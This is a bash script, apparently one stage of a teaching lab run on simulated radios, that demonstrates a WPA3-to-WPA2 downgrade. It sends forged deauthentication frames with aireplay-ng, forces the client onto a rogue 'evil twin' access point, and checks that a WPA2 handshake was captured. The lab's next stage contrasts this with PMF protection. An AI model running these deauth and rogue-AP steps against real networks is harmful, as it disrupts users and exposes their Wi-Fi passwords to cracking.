#!/usr/bin/env bash
# STAGE 4 — Downgrade (Act 2, Part 2): forged deauths -> client onto WPA2
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/lib.sh"
need_root

banner "STAGE 4 — Downgrade attack: deauth -> roaming -> WPA2 (Evil Twin)"

TGT_BSSID=$(mac_in_ns "$NS_TGT" "$IF_TGT")
ROGUE_BSSID=$(mac_in_ns "$NS_ROGUE" "$IF_ROGUE")
CLI_MAC=$(mac_in_ns "$NS_CLI" "$IF_CLI")

echo "[*] Target AP (WPA3/transition): $TGT_BSSID  (channel $CH_TARGET)"
echo "[*] Rogue AP (WPA2 only)       : $ROGUE_BSSID (channel $CH_ROGUE)"
echo "[*] Client                     : $CLI_MAC"
echo

echo "[*] Sending forged deauth frames to the client (PMF is optional -> takes effect) ..."
ip netns exec "$NS_ATK" aireplay-ng --deauth 10 \
    -a "$TGT_BSSID" -c "$CLI_MAC" \
    -D --ignore-negative-one "$IF_MON1" || true

sleep 2
echo "[*] Client status immediately after deauth:"
client_status
echo

# ----------------------------------------------------------------------------
# NOTE ON THE HONESTY OF THE SIMULATION:
# Plain mac80211_hwsim does NOT model signal strength/path loss. Therefore the
# client does not automatically pick "the stronger" rogue AP after the deauth.
# We therefore trigger the roaming to the rogue BSSID deterministically to show
# the RESULT (the downgraded WPA2 association + 4-way handshake).
# The signal-strength-driven variant is Layer 2 (wmediumd, see README).
# ----------------------------------------------------------------------------
echo "[*] Triggering re-scan and forcing roaming to the rogue AP (WPA2) ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" scan >/dev/null 2>&1 || true
sleep 4
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" roam "$ROGUE_BSSID" >/dev/null 2>&1 || true

echo "[*] Waiting for (re-)association ..."
for i in $(seq 1 15); do
  state=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^wpa_state=//p')
  [[ "$state" == "COMPLETED" ]] && break
  sleep 1
done

echo
echo "[+] Client status after the attack:"
client_status
echo
km=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^key_mgmt=//p')
bssid=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
if [[ "$km" == "WPA-PSK" && "${bssid,,}" == "${ROGUE_BSSID,,}" ]]; then
  echo "[+] DOWNGRADE COMPLETE: key_mgmt=WPA-PSK on the rogue BSSID."
  echo "    Previously SAE (WPA3), now WPA2-PSK -> the WPA2 4-way handshake is in $CAP_CH6."
else
  echo "[i] key_mgmt=$km, bssid=$bssid — the client may have re-selected the target AP."
  echo "    Run the script again or use Layer 2 (wmediumd) for real signal-driven roaming."
fi
echo
echo "    Continue with: sudo ./05_pmf_contrast.sh   (defense contrast)"
